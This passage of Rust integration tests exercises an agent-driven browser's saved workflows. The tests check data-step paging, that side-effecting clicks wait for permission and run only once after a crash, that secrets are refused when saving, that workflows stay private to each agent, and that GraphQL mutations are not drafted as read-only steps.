        ["bob post 1", "bob post 2", "bob post 3", "bob post 4"]
    );
    // Time saved: the learning run by hand against this run.
    let info = a.ok("workflow.list", json!({}))["workflows"]
        .as_array()
        .unwrap()
        .iter()
        .find(|w| w["name"] == "feed-items")
        .unwrap()
        .clone();
    // The page load counts: the first action's start, not its end (here the run is as quick, so nothing is saved).
    assert!(info["learn_ms"].as_u64().unwrap_or(0) > 0, "{info}");
    // A version's first run checks its data step against the page: here the page shows bob's posts while the
    // request fetches alice's, so it diverges instead of returning the wrong list.
    let mut mismatch = draft.clone();
    mismatch["name"] = json!("mismatch");
    mismatch["steps"][0]["url"] = json!(format!("{base}/net/wf/bob"));
    mismatch["steps"]
        .as_array_mut()
        .unwrap()
        .insert(1, json!({"kind": "wait", "text": "loaded"}));
    if mismatch["steps"].as_array().unwrap().last().unwrap()["kind"] != "result" {
        mismatch["steps"]
            .as_array_mut()
            .unwrap()
            .push(json!({"kind": "result", "value": "{items}"}));
    }
    a.ok("workflow.save", mismatch);
    let r = a.ok(
        "workflow.run",
        json!({"name": "mismatch", "params": {"user": "alice"}}),
    );
    assert_eq!(r["status"], "diverged", "{r}");
    assert!(r["reason"].as_str().unwrap().contains("first run"), "{r}");
    a.ok("workflow.delete", json!({"name": "mismatch"}));
    // The data requests went out from the workflow's page, through the engine (its TLS and cookies), not from
    // the proxy's own client: the proxy saw them as that page's traffic.
    let sent = a.ok("net.list", json!({"url": "/net/wf/api/bob"}))["exchanges"].clone();
    assert!(
        sent.as_array()
            .unwrap()
            .iter()
            .any(|e| e["page"] == r["page"]),
        "{sent}"
    );
    // Finished by the agent: page until the post, pick it, return a field of it. A reference the runner can't fill
    // is refused when saving, not left in the result.
    let mut finished = draft.clone();
    finished["params"] = json!(["user", "match"]);
    let steps = finished["steps"].as_array_mut().unwrap();
    let last = steps.len() - 1;
    steps[last] = json!({"kind": "result", "value": "{items[0].text}"});
    for s in steps.iter_mut().filter(|s| s["kind"] == "data") {
        s["until"] = json!({"field": "text", "contains": "{match}"});
    }
    assert_eq!(
        a.call("workflow.save", finished.clone()),
        Err("invalid_request".into())
    );
    assert!(
        a.last_error.to_string().contains("{items[0].text}"),
        "{}",
        a.last_error
    );
    let steps = finished["steps"].as_array_mut().unwrap();
    steps[last] = json!({"kind": "pick", "into": "post", "from": "items", "field": "text", "contains": "{match}"});
    steps.push(json!({"kind": "result", "value": "found: {post.text}"}));
    a.ok("workflow.save", finished);
    let r = a.ok(
        "workflow.run",
        json!({"name": "feed-items", "params": {"user": "bob", "match": "POST 3"}}),
    );
    assert_eq!(r["result"], "found: bob post 3", "{r}");
    let r = a.ok(
        "workflow.run",
        json!({"name": "feed-items", "params": {"user": "bob", "match": "post 99"}}),
    );
    assert_eq!(r["status"], "diverged", "{r}");
    a.ok("workflow.delete", json!({"name": "feed-items"}));

    // A data request that answers one object, not a list (an oEmbed answer): it is the one item. (It diverged with
    // "no item list at " and nothing after it.)
    let one = json!({
        "name": "item-meta",
        "scope": {"origin": "fixture.test"},
        "params": ["id"],
        "steps": [
            {"kind": "open", "url": format!("{base}/net/wf/item/{{id}}")},
            {"kind": "data", "into": "meta", "url": format!("{base}/net/wf/meta/{{id}}")},
            {"kind": "result", "value": "{meta}"}
        ]
    });
    a.ok("workflow.save", one);
    let r = a.ok(
        "workflow.run",
        json!({"name": "item-meta", "params": {"id": "77"}}),
    );
    assert_eq!(r["status"], "done", "{r}");
    // No fields named: the item whole.
    let whole = r["result"].to_string();
    assert!(
        whole.contains("Item 77") && whole.contains("author_name"),
        "{r}"
    );
    a.ok("workflow.delete", json!({"name": "item-meta"}));

    // A page's data (`extract`) made into what the task needs (`transform`, code kept in the step that runs with
    // nothing of the browser's): open → extract → transform → result, nothing asked of the agent on the way.
    let rich = json!({
        "name": "item-rich",
        "scope": {"origin": "fixture.test"},
        "params": ["id"],
        "steps": [
            {"kind": "open", "url": format!("{base}/net/wf/item/{{id}}")},
            {"kind": "extract", "kinds": ["jsonld", "meta"], "into": "page_data"},
            {"kind": "transform", "inputs": {"data": "{page_data}"}, "into": "metadata", "code":
                "const v = inputs.data.jsonld.find((x) => x['@type'] === 'VideoObject'); \
                 const [, h, m, s] = /PT(\\d+)H(\\d+)M(\\d+)S/.exec(v.duration).map(Number); \
                 return { title: v.name, seconds: h * 3600 + m * 60 + s, \
                   views: Number(v.interactionStatistic.userInteractionCount), browser: typeof __pw_call };"},
            {"kind": "result", "value": "{metadata}"}
        ]
    });
    a.ok("workflow.save", rich.clone());
    let r = a.ok(
        "workflow.run",
        json!({"name": "item-rich", "params": {"id": "77"}}),
    );
    assert_eq!(r["status"], "done", "{r}");
    let got = match &r["result"] {
        Value::String(t) => serde_json::from_str::<Value>(t).unwrap(),
        v => v.clone(),
    };
    assert_eq!(
        got,
        json!({"title": "Item 77", "seconds": 3723, "views": 12345, "browser": "undefined"}),
        "{r}"
    );
    // A transform that throws: the run diverges and says why.
    let mut broken = rich;
    broken["steps"][2]["code"] = json!("throw new Error('no video on this page');");
    a.ok("workflow.save", broken);
    let r = a.ok(
        "workflow.run",
        json!({"name": "item-rich", "params": {"id": "77"}}),
    );
    assert_eq!(r["status"], "diverged", "{r}");
    assert!(
        r["reason"]
            .as_str()
            .unwrap_or_default()
            .contains("no video on this page"),
        "{r}"
    );
    a.ok("workflow.delete", json!({"name": "item-rich"}));
    a.ok("page.close", json!({"page": p}));

    let spec = json!({
        "name": "quote-post",
        "scope": {"origin": "fixture.test"},
        "params": ["user", "match"],
        "steps": [
            {"kind": "open", "url": format!("{base}/net/wf/{{user}}")},
            {"kind": "wait", "text": "loaded"},
            {"kind": "data", "into": "posts", "url": format!("{base}/net/wf/api/{{user}}"),
             "headers": [{"name": "Authorization", "value": auth}],
             "list": "items", "fields": {"id": "id", "text": "text"},
             "cursor": {"param": "cursor", "path": "next"},
             "until": {"field": "text", "contains": "{match}"}},
            {"kind": "input", "into": "post", "question": "Which post?", "choices": "posts", "show": "text"},
            {"kind": "find", "into": "link", "role": "link", "url_contains": "/status/{post.id}", "scroll": 3},
            {"kind": "find", "into": "button", "role": "button", "name": "Post"},
            {"kind": "act", "action": "click", "target": "button", "side_effect": true},
            {"kind": "result", "value": "{post.id}"}
        ]
    });
    let info = a.ok("workflow.save", spec.clone());
    assert_eq!(
        (info["version"].as_u64(), info["side_effects"].as_bool()),
        (Some(1), Some(true))
    );
    let listed = a.ok(
        "workflow.list",
        json!({"url": format!("{base}/net/wf/bob")}),
    );
    assert_eq!(listed["workflows"][0]["name"], "quote-post");

    // Run: the data step pages until the post, then the run asks which one.
    let sent = fx.net_requests().len();
    let r = a.ok(
        "workflow.run",
        json!({"name": "quote-post", "params": {"user": "alice", "match": "to quote"}}),
    );
    assert_eq!(r["status"], "needs_input", "{r}");
    let choices = r["choices"].as_array().unwrap().clone();
    assert_eq!(choices.len(), 6, "two pages, stopped at the match: {r}");
    let pick = choices
        .iter()
        .position(|c| c == "the one to quote")
        .unwrap();
    assert!(
        fx.net_requests()[sent..]
            .iter()
            .any(|l| l == "GET /net/wf/api/alice auth=Bearer PW_CANARY_WF_7777"),
        "the data step sent the live token"
    );
    assert!(!r.to_string().contains("PW_CANARY"), "{r}");
    // The choice, then the side effect is held back until allowed.
    let r = a.ok(
        "workflow.run",
        json!({"name": "quote-post", "resume": r["state"], "answer": pick}),
    );
    assert_eq!(r["status"], "needs_input", "{r}");
    assert!(
        r["question"].as_str().unwrap().contains("outside the page"),
        "{r}"
    );
    let held = r["state"].clone();
    let r = a.ok(
        "workflow.run",
        json!({"name": "quote-post", "resume": held, "allow_side_effects": true}),
    );
    assert_eq!(r["status"], "done", "{r}");
    // The same paused state again: refused, so the side effect doesn't run twice.
    assert!(
        a.call(
            "workflow.run",
            json!({"name": "quote-post", "resume": held, "allow_side_effects": true})
        )
        .is_err()
    );
    assert_eq!(r["result"], "alice-4");
    let pages = a.ok("page.list", json!({}))["pages"].clone();
    let page = pages
        .as_array()
        .unwrap()
        .iter()
        .find(|x| x["page"] == r["page"])
        .unwrap();
    assert_eq!(page["title"], "posted");

    // A changed site: the data step diverges, with the step and the reason.
    let r = a.ok(
        "workflow.run",
        json!({"name": "quote-post", "params": {"user": "nobody", "match": "x"}}),
    );
    assert_eq!(r["status"], "diverged", "{r}");
    assert_eq!(r["step"], 1, "the page loads but never says loaded: {r}");
    let info = a.ok("workflow.list", json!({}))["workflows"][0].clone();
    assert_eq!(
        (info["runs"].as_u64(), info["divergences"].as_u64()),
        (Some(2), Some(1))
    );

    // Secrets can't be saved.
    let mut leaky = spec.clone();
    leaky["steps"][2]["headers"][0]["value"] = json!("Bearer PW_CANARY_WF_7777");
    assert!(
        a.call("workflow.save", leaky).is_err(),
        "credential header in the clear"
    );
    let mut leaky = spec.clone();
    leaky["steps"][1]["text"] = json!("PW_CANARY_WF_7777");
    assert!(
        a.call("workflow.save", leaky).is_err(),
        "a known secret anywhere"
    );

    // Private to its agent.
    let mut b = Agent::connect(app.profile());
    b.ok("hello", json!({"protocol": "0.1", "token": "otheragent"}));
    assert_eq!(b.ok("workflow.list", json!({}))["workflows"], json!([]));
    assert!(
        b.call(
            "workflow.run",
            json!({"name": "quote-post", "params": {"user": "alice", "match": "x"}})
        )
        .is_err()
    );
    let stored = std::fs::read_to_string(app.profile().join("agent-workflows.json")).unwrap();
    assert!(!stored.contains("PW_CANARY"), "{stored}");

    // After a restart the session doesn't know the token its placeholder stands for: the data step loads the
    // workflow's page again with its traffic recorded (`net.capture`), and the request goes through.
    a.ok("workflow.save", draft.clone());
    // A run paused before its side effect, kept across the restart.
    let r = a.ok(
        "workflow.run",
        json!({"name": "quote-post", "params": {"user": "alice", "match": "to quote"}}),
    );
    let r = a.ok(
        "workflow.run",
        json!({"name": "quote-post", "resume": r["state"], "answer": pick}),
    );
    assert_eq!(r["status"], "needs_input", "{r}");
    let paused = r["state"].clone();
    assert_ne!(paused["run"], held["run"], "{paused}");
    let profile = app.quit_keep_profile();
    let mut app = App::launch_env_in(
        profile,
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_NET_HOSTS", &hosts)],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "wfagent"}));
    let r = a.ok(
        "workflow.run",
        json!({"name": "feed-items", "params": {"user": "bob"}}),
    );
    assert_eq!(r["status"], "done", "{r}");
    assert_eq!(r["result"].as_array().map(Vec::len), Some(4), "{r}");
    // The paused run resumes after the restart; its page is gone, so it stops at the step that needs it.
    let r = a.ok(
        "workflow.run",
        json!({"name": "quote-post", "resume": paused, "allow_side_effects": true}),
    );
    assert_eq!(r["status"], "diverged", "{r}");
    // The finished run is still refused.
    assert!(
        a.call(
            "workflow.run",
            json!({"name": "quote-post", "resume": held, "allow_side_effects": true})
        )
        .is_err()
    );
    let runs = std::fs::read_to_string(app.profile().join("workflow-runs.json")).unwrap();
    assert!(runs.contains(paused["run"].as_str().unwrap()), "{runs}");
    app.quit();
}

/// IT-247: a workflow's side effect runs once even when the browser is killed right after it. The run is
/// paused before its side effect, resumed with it allowed, and the browser is `kill -9`ed as soon as the server
/// counts the order, while the run still waits. Resuming the same paused state after the restart is allowed (the
/// run ended with the browser), but the marked step isn't repeated: the server still counts one order. A click
/// sent with a `request_id` before the kill returns its first result when retried after it, without acting.
#[test]
#[ignore]
fn it247_side_effect_once_after_kill() {
    use serde_json::json;
    let fx = Fixtures::start();
    // Through the proxy (a made-up host), so the effect report sees the click's request.
    let host = format!("fixture.test:{}", fx.port());
    let hosts = format!("{host}=127.0.0.1:{}", fx.port());
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_NET_HOSTS", &hosts)],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "shopper"}));
    let shop = format!("http://{host}/net/shop");
    a.ok(
        "workflow.save",
        json!({
            "name": "buy",
            "description": "buy the thing",
            "scope": {"origin": "fixture.test"},
            "steps": [
                {"kind": "open", "url": shop},
                {"kind": "find", "into": "buy", "role": "button", "name": "Buy"},
                {"kind": "act", "action": "click", "target": "buy", "side_effect": true},
                {"kind": "wait", "text": "never shown", "timeout_ms": 5000},
                {"kind": "result", "value": "bought"}
            ]
        }),
    );
    let orders = |fx: &Fixtures| {
        fx.net_requests()
            .iter()
            .filter(|l| l.starts_with("POST /net/order"))
            .count()
    };
    // A plain click with a request_id, to retry after the restart (D-28).
    let p = a.ok("page.open", json!({"url": shop}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": p}));
    let buy = node(&tree, "button", "Buy")["ref"].clone();
    let click = json!({"page": p, "target": {"ref": buy}, "request_id": "order-1"});
    let first = a.ok("act.click", click.clone());
    let start = Instant::now();
    while orders(&fx) == 0 {
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "the first click didn't order"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    // The effect report lists the request the click sent (D-10).
    let sent = first["effects"]["requests"].to_string();
    assert!(
        sent.contains("POST") && sent.contains("/net/order"),
        "{first}"
    );

    let r = a.ok("workflow.run", json!({"name": "buy"}));
    assert_eq!(r["status"], "needs_input", "{r}");
    let held = r["state"].clone();

    // Resumed on another connection of the same agent; killed once the order is counted.
    let profile = app.profile().to_path_buf();
    let resume = held.clone();
    let runner = std::thread::spawn(move || {
        let mut b = Agent::connect(&profile);
        b.ok("hello", json!({"protocol": "0.1", "token": "shopper"}));
        let _ = b.call(
            "workflow.run",
            json!({"name": "buy", "resume": resume, "allow_side_effects": true}),
        );
    });
    let start = Instant::now();
    while orders(&fx) < 2 {
        assert!(
            start.elapsed() < Duration::from_secs(30),
            "the click never happened"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    let profile = app.kill_keep_profile();
    let _ = runner.join();
    assert_eq!(orders(&fx), 2);

    let mut app = App::launch_env_in(
        profile,
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_NET_HOSTS", &hosts)],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "shopper"}));
    let r = a.ok(
        "workflow.run",
        json!({"name": "buy", "resume": held, "allow_side_effects": true}),
    );
    // The click started and the browser died before the run saw it finish: the order may or may not exist. Said as
    // such (`unknown_outcome`), never run again and never called done.
    assert_eq!(r["status"], "unknown_outcome", "{r}");
    assert!(
        r["what"].as_str().unwrap_or_default().contains("step"),
        "{r}"
    );
    // Asked again without checking: the same answer, still not repeated.
    let again = a.ok(
        "workflow.run",
        json!({"name": "buy", "resume": r["state"].clone(), "allow_side_effects": true}),
    );
    assert_eq!(again["status"], "unknown_outcome", "{again}");
    // Checked (the order is there): the run goes on after that step, without clicking it again, to the wait that
    // never ends (it diverges there, its own step, not the click).
    let went = a.ok(
        "workflow.run",
        json!({"name": "buy", "resume": r["state"].clone(), "allow_side_effects": true, "it_happened": true}),
    );
    assert_eq!(went["status"], "diverged", "{went}");
    assert_eq!(went["step"], 3, "{went}");
    std::thread::sleep(Duration::from_millis(500));
    // The plain click's retry: its first result, without clicking (the page doesn't even exist any more).
    assert_eq!(a.ok("act.click", click.clone()), first);
    let mut other = click.clone();
    other["target"]["ref"] = json!(9999);
    assert!(
        a.call("act.click", other).is_err(),
        "the same id for another request"
    );
    assert_eq!(orders(&fx), 2, "an order was placed again");
    app.quit();
}

/// IT-251: a request that changes state is never drafted as a silent data step. A feed loaded with a GraphQL
/// query becomes a `data` step that saves as it is (a query reads); one loaded with a GraphQL mutation gets no
/// `data` step, only a note. A non-GET `data` step saves only when marked `read: true`, and a mutation never.
#[test]
#[ignore]
fn it251_state_changing_requests_stay_actions() {
    use serde_json::json;
    let fx = Fixtures::start();
    let host = format!("fixture.test:{}", fx.port());
    let hosts = format!("{host}=127.0.0.1:{}", fx.port());
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_NET_HOSTS", &hosts)],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "gqlagent"}));
    a.ok("net.config", json!({"bodies": true}));
    let learn = |a: &mut Agent, op: &str| {
        let p = a.ok(
            "page.open",
            json!({"url": format!("http://{host}/net/gql/{op}")}),
        )["page"]
            .clone();
        a.ok(
            "wait.text",
            json!({"page": p, "text": "graph three", "timeout_ms": 10_000}),
        );
        a.ok(
            "workflow.learn",
            json!({"name": format!("gql-{op}"), "page": p}),
        )
    };

    let learned = learn(&mut a, "query");
    let draft = learned["draft"].clone();
    let data = draft["steps"]
        .as_array()
        .unwrap()
        .iter()
        .find(|s| s["kind"] == "data")
        .unwrap_or_else(|| panic!("no data step: {learned}"))
        .clone();
    assert_eq!(data["method"], "POST", "{data}");
    assert_ne!(data["read"], true, "never assumed: {data}");
    assert!(learned.to_string().contains("GraphQL query"), "{learned}");
    let mut spec = draft.clone();
    spec["steps"]
        .as_array_mut()
        .unwrap()
        .push(json!({"kind": "result", "value": "{items}"}));
    a.ok("workflow.save", spec.clone());

    // The same request as a plain POST: saving needs the agent's word.
    let i = spec["steps"]
        .as_array()
        .unwrap()
        .iter()
        .position(|s| s["kind"] == "data")
        .unwrap();
    spec["steps"][i]["body"] = json!("{\"term\":\"x\"}");
    assert!(a.call("workflow.save", spec.clone()).is_err());
    spec["steps"][i]["read"] = json!(true);
    a.ok("workflow.save", spec.clone());
    // A mutation: never, even marked.
    spec["steps"][i]["body"] = json!("{\"query\":\"mutation { like }\"}");
    assert!(a.call("workflow.save", spec).is_err());

    let learned = learn(&mut a, "mutation");
    assert!(
        !learned["draft"]["steps"]
            .as_array()
            .unwrap()
            .iter()
            .any(|s| s["kind"] == "data"),
        "{learned}"
    );
    assert!(
        learned.to_string().contains("GraphQL mutation"),
        "{learned}"
    );
    app.quit();
}

/// IT-240: a sign-up workflow, as a real agent saved one on a sign-up site: fields typed, a plan chosen with
/// `select` (options sharing a prefix), terms checked, the emailed code taken from the page's text with `match`.
/// Saving warns where a click isn't followed by a check of the page; with the `wait`, a taken username diverges at
/// that step instead of going on.
#[test]
#[ignore]
fn it240_signup_workflow() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "signup-agent"}));
    let find = |into: &str, role: &str, name: &str| json!({"kind": "find", "into": into, "role": role, "name": name});
    let act = |action: &str, target: &str, text: Option<&str>| {
        let mut s = json!({"kind": "act", "action": action, "target": target});
        if let Some(t) = text {
            s["text"] = json!(t);
        }
        s
    };
    let mut steps = vec![
        json!({"kind": "open", "url": fx.url("/wf/signup")}),
        find("user_field", "textbox", "Username"),
        act("type", "user_field", Some("{user}")),
        find("plan_field", "combobox", "Plan"),
        act("select", "plan_field", Some("{plan}")),
        find("terms", "checkbox", "I accept the terms"),
        act("check", "terms", None),
        find("next", "button", "Next"),
        act("click", "next", None),
        json!({"kind": "read", "into": "mail"}),
        json!({"kind": "match", "into": "code", "from": "mail", "pattern": "code is (\\d{6})"}),
        find("code_field", "textbox", "Code"),
        act("type", "code_field", Some("{code}")),
        find("verify", "button", "Verify"),
        act("click", "verify", None),
    ];
    let spec = |steps: &[Value]| json!({"name": "signup", "scope": {"origin": "127.0.0.1"}, "params": ["user", "plan"], "steps": steps});
    // A variable named like a parameter would replace it (an agent's `find` into `plan` did).
    let mut shadowing = steps.clone();
    shadowing[3]["into"] = json!("plan");
    shadowing[4]["target"] = json!("plan");
    assert_eq!(
        a.call("workflow.save", spec(&shadowing)),
        Err("invalid_request".into())
    );
    // Unchecked clicks are pointed out (after Next, and at the end), not refused.
    let info = a.ok("workflow.save", spec(&steps));
    let warnings = info["warnings"].as_array().unwrap();
    assert_eq!(warnings.len(), 2, "{info}");
    assert!(
        warnings[0].as_str().unwrap().starts_with("step 9:"),
        "{info}"
    );
    steps.insert(
        9,
        json!({"kind": "wait", "text": "Check your email", "timeout_ms": 3000}),
    );
    steps.push(json!({"kind": "wait", "text": "Welcome"}));
    // Another page read in a tab of its own: the workflow's tab stays on the sign-up.
    steps.push(json!({"kind": "read", "into": "other", "url": fx.url("/page?title=Mailbox")}));
    steps.push(json!({"kind": "result", "value": "{code}"}));
    let info = a.ok("workflow.save", spec(&steps));
    assert!(info.get("warnings").is_none(), "{info}");
    // A second `open` (it moves the workflow to the new tab) and an unused parameter are pointed out.
    let mut moved = steps.clone();
    moved.insert(
        10,
        json!({"kind": "open", "url": fx.url("/page?title=Mailbox")}),
    );
    let mut unused = spec(&moved);
    unused["params"] = json!(["user", "plan", "nickname"]);
    assert_eq!(
        a.call("workflow.save", unused),
        Err("invalid_request".into())
    );
    assert!(
        a.last_error
            .to_string()
            .contains("parameter `nickname` isn't used"),
        "a value a run would ignore: {}",
        a.last_error
    );
    let warnings = a.ok("workflow.save", spec(&moved))["warnings"].to_string();
    assert!(warnings.contains("step 11: a second `open`"), "{warnings}");
    a.ok("workflow.save", spec(&steps));

    // A value the workflow has no parameter for is refused, not ignored.
    assert_eq!(
        a.call(
            "workflow.run",
            json!({"name": "signup", "params": {"user": "ada", "plan": "Pro", "theme": "Dark"}})
        ),
        Err("invalid_request".into())
    );
    let r = a.ok(
        "workflow.run",
        json!({"name": "signup", "params": {"user": "ada", "plan": "Pro"}}),
    );
    assert_eq!(r["status"], "done", "{r}");
    assert_eq!(r["result"], "482913");
    let text = a.ok("tree.read", json!({"page": r["page"]}))["text"].clone();
    assert!(
        text.as_str().unwrap().contains("Welcome, ada (Pro)"),
        "{text}"
    );

    // A refused form stops the run at the check after it.
    let r = a.ok(
        "workflow.run",
        json!({"name": "signup", "params": {"user": "taken", "plan": "Premium"}}),
    );
    assert_eq!(r["status"], "diverged", "{r}");
    assert_eq!(r["step"], 9, "{r}");
    let reason = r["reason"].as_str().unwrap();
    assert!(reason.contains("Check your email"), "{r}");
    assert!(
        reason.contains("the page says \"That username is taken\""),
        "the page's own message: {r}"
    );

    // A divergence after a side effect says it already ran, so the caller doesn't run the workflow again. `^` and
    // `$` in a pattern match at each line of a text.
    steps[15]["side_effect"] = json!(true);
    let last = steps.len() - 1;
    steps.insert(last, json!({"kind": "read", "into": "page_text"}));
    steps.insert(
        last + 1,
        json!({"kind": "match", "into": "welcome", "from": "page_text", "pattern": "^Welcome, (.+)$"}),
    );
    steps.insert(
        last + 2,
        json!({"kind": "match", "into": "nothing", "from": "page_text", "pattern": "^Goodbye"}),
    );
    a.ok("workflow.save", spec(&steps));
    let r = a.ok(
        "workflow.run",
        json!({"name": "signup", "params": {"user": "ada", "plan": "Premium"}, "allow_side_effects": true}),
    );
    assert_eq!(r["status"], "diverged", "{r}");
    assert_eq!(r["state"]["vars"]["welcome"], "ada (Premium)", "{r}");
    assert_eq!(r["side_effects_done"], json!([15]), "{r}");
    assert!(
        r["reason"]
            .as_str()
            .unwrap()
            .contains("step 16 already ran"),
        "{r}"
    );

    // Learned from the journal: the same sign-up done by hand becomes find + act steps. Typed text that was one of
    // the inputs becomes its parameter (the journal never holds the text); the code, typed but no input, becomes a
    // parameter of its own, with a note; the last click is marked as a side effect.
    let p = a.ok("page.open", json!({"url": fx.url("/wf/signup")}))["page"].clone();
    let at = |a: &mut Agent, role: &str, name: &str| {
        let tree = a.ok("tree.view", json!({"page": p}));
        node(&tree, role, name)["ref"].clone()
    };
    let r = at(&mut a, "textbox", "Username");
    a.ok(
        "act.type",
        json!({"page": p, "target": {"ref": r}, "text": "wrong"}),
    );
    a.ok(
        "act.type",
        json!({"page": p, "target": {"ref": r}, "text": "learner", "clear": true}),
    );
    let r = at(&mut a, "combobox", "Plan");
    a.ok(
        "act.select",
        json!({"page": p, "target": {"ref": r}, "label": "Premium"}),
    );
    let r = at(&mut a, "checkbox", "I accept the terms");
    a.ok("act.check", json!({"page": p, "target": {"ref": r}}));
    let r = at(&mut a, "button", "Next");
    a.ok("act.click", json!({"page": p, "target": {"ref": r}}));
    let r = at(&mut a, "textbox", "Code");
    a.ok(
        "act.type",
        json!({"page": p, "target": {"ref": r}, "text": "482913"}),
    );
    let r = at(&mut a, "button", "Verify");
    a.ok("act.click", json!({"page": p, "target": {"ref": r}}));
    let journal = a.ok("journal.query", json!({"page": p})).to_string();
    assert!(
        !journal.contains("learner") && !journal.contains("482913"),
        "{journal}"
    );
    let learned = a.ok(
        "workflow.learn",
        json!({"name": "signup-learned", "page": p, "inputs": {"user": "learner", "plan": "Premium", "theme": "Dark"}}),
    );
    let draft = &learned["draft"];
    let kinds: Vec<String> = draft["steps"]
        .as_array()
        .unwrap()
        .iter()
        .map(|s| match s["kind"].as_str().unwrap() {
            "act" => format!(
                "{}:{}",
                s["action"].as_str().unwrap(),
                s["text"].as_str().unwrap_or("")
            ),
            "find" => format!("find {}", s["name"].as_str().unwrap()),
            k => k.to_string(),
        })
        .collect();
    assert_eq!(
        kinds[..13],
        [
            "open",
            "find Username",
            "type:{user}",
            "find Plan",
            "select:{plan}",
            "find I accept the terms",
            "check:",
            "find Next",
            "click:",
            "input",
            "find Code",
            "type:{code_text}",
            "find Verify",
        ],
        "{learned}"
    );
    // The emailed code: asked for on each run, not a parameter (D-36).
    assert_eq!(draft["steps"][13]["side_effect"], true, "{learned}");
    assert_eq!(
        draft["params"],
        json!(["plan", "theme", "user"]),
        "{learned}"
    );
    // An input nothing set (a default left as it was) is pointed out.
    assert!(
        learned["notes"]
            .to_string()
            .contains("`theme` isn't in any step"),
        "{learned}"
    );
    assert!(
        learned["notes"].to_string().contains("`code_text`"),
        "{learned}"
    );

    // In a feed: a click on a post's link becomes "find the post by the input its text holds, then the link inside
    // it" (the link's own path without the post's id), so another run finds another post's link.
    let p = a.ok("page.open", json!({"url": fx.url("/edit")}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": p}));
    let r = node(&tree, "link", "Oct 2")["ref"].clone();
    a.ok("act.click", json!({"page": p, "target": {"ref": r}}));
    let learned = a.ok(
        "workflow.learn",
        json!({"name": "feed-post", "page": p, "inputs": {"match": "second post"}}),
    );
    let steps = learned["draft"]["steps"].as_array().unwrap();
    assert_eq!(steps[1]["role"], "article", "{learned}");
    assert_eq!(steps[1]["name"], "{match}", "{learned}");
    assert_eq!(steps[2]["within"], steps[1]["into"], "{learned}");
    assert_eq!(steps[2]["url_contains"], "/status/", "{learned}");
    // Learned without an input naming the post: the agent chose it, so each run asks which (D-36).
    let chosen = a.ok(
        "workflow.learn",
        json!({"name": "feed-post-chosen", "page": p}),
    );
    let csteps = chosen["draft"]["steps"].as_array().unwrap();
    let ask = csteps
        .iter()
        .position(|s| s["kind"] == "input")
        .unwrap_or_else(|| panic!("no input step: {chosen}"));
    let choice = csteps[ask]["into"].as_str().unwrap().to_string();
    assert_eq!(csteps[ask + 1]["role"], "article", "{chosen}");
    assert_eq!(csteps[ask + 1]["name"], format!("{{{choice}}}"), "{chosen}");
    // The review: one line per step, the side effect marked.
    let review = chosen["steps"].to_string();
    assert!(
        review.contains("1. ") && review.contains("[side effect: asks first]"),
        "{chosen}"
    );
    a.ok("workflow.save", chosen["draft"].clone());
    let r = a.ok("workflow.run", json!({"name": "feed-post-chosen"}));
    assert_eq!(r["status"], "needs_input", "{r}");
    let r = a.ok(
        "workflow.run",
        json!({"name": "feed-post-chosen", "resume": r["state"], "answer": "FIRST post", "allow_side_effects": true}),
    );
    assert_eq!(r["status"], "done", "{r}");
    // The learned post's text written in as a constant (where `{match}` was meant) is refused.
    let mut constant = learned["draft"].clone();
    constant["steps"]
        .as_array_mut()
        .unwrap()
        .insert(1, json!({"kind": "wait", "text": "second post"}));
    assert_eq!(
        a.call("workflow.save", constant),
        Err("invalid_request".into())
    );
    assert!(
        a.last_error.to_string().contains("write `{match}`"),
        "{}",
        a.last_error
    );
    a.ok("workflow.save", learned["draft"].clone());
    // Learned again under the saved name, without the input: the review shows the change.
    let again = a.ok("workflow.learn", json!({"name": "feed-post", "page": p}));
    let changes = again["changes"].to_string();
    assert!(
        changes.contains("+ ") && changes.contains("ask \\\"Which article?"),
        "{again}"
    );
    let r = a.ok(
        "workflow.run",
        json!({"name": "feed-post", "params": {"match": "FIRST post"}, "allow_side_effects": true}),
    );
    assert_eq!(r["status"], "done", "{r}");
    let url = a.ok("page.list", json!({}))["pages"]
        .as_array()
        .unwrap()
        .iter()
        .find(|q| q["page"] == r["page"])
        .unwrap()["url"]
        .clone();
    assert!(url.as_str().unwrap().ends_with("/status/1"), "{url}");

    // Workflows reuse each other: a page opened at what another workflow gave becomes `run` + `open {its result}`.
    // The workflow run inside can neither ask nor have side effects.
    a.ok(
        "workflow.save",
        json!({"name": "find-form", "scope": {"origin": "127.0.0.1"}, "params": ["match"], "steps": [
            {"kind": "open", "url": fx.url("/edit")},
            {"kind": "find", "into": "post", "role": "article", "name": "{match}"},
            {"kind": "result", "value": fx.url("/wf/signup?from={match}")},
        ]}),
    );
    let found = a.ok(
        "workflow.run",
        json!({"name": "find-form", "params": {"match": "second"}}),
    );
    let form_url = found["result"].as_str().unwrap().to_string();
    let p = a.ok("page.open", json!({"url": form_url}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": p}));
    let r = node(&tree, "textbox", "Username")["ref"].clone();
    a.ok(
        "act.type",
        json!({"page": p, "target": {"ref": r}, "text": "chained"}),
    );
    let learned = a.ok(
        "workflow.learn",
        json!({"name": "chained", "page": p, "inputs": {"match": "second", "user": "chained"}}),
    );
    let steps = learned["draft"]["steps"].clone();
    assert_eq!(steps[0]["kind"], "run", "{learned}");
    assert_eq!(steps[0]["workflow"], "find-form", "{learned}");
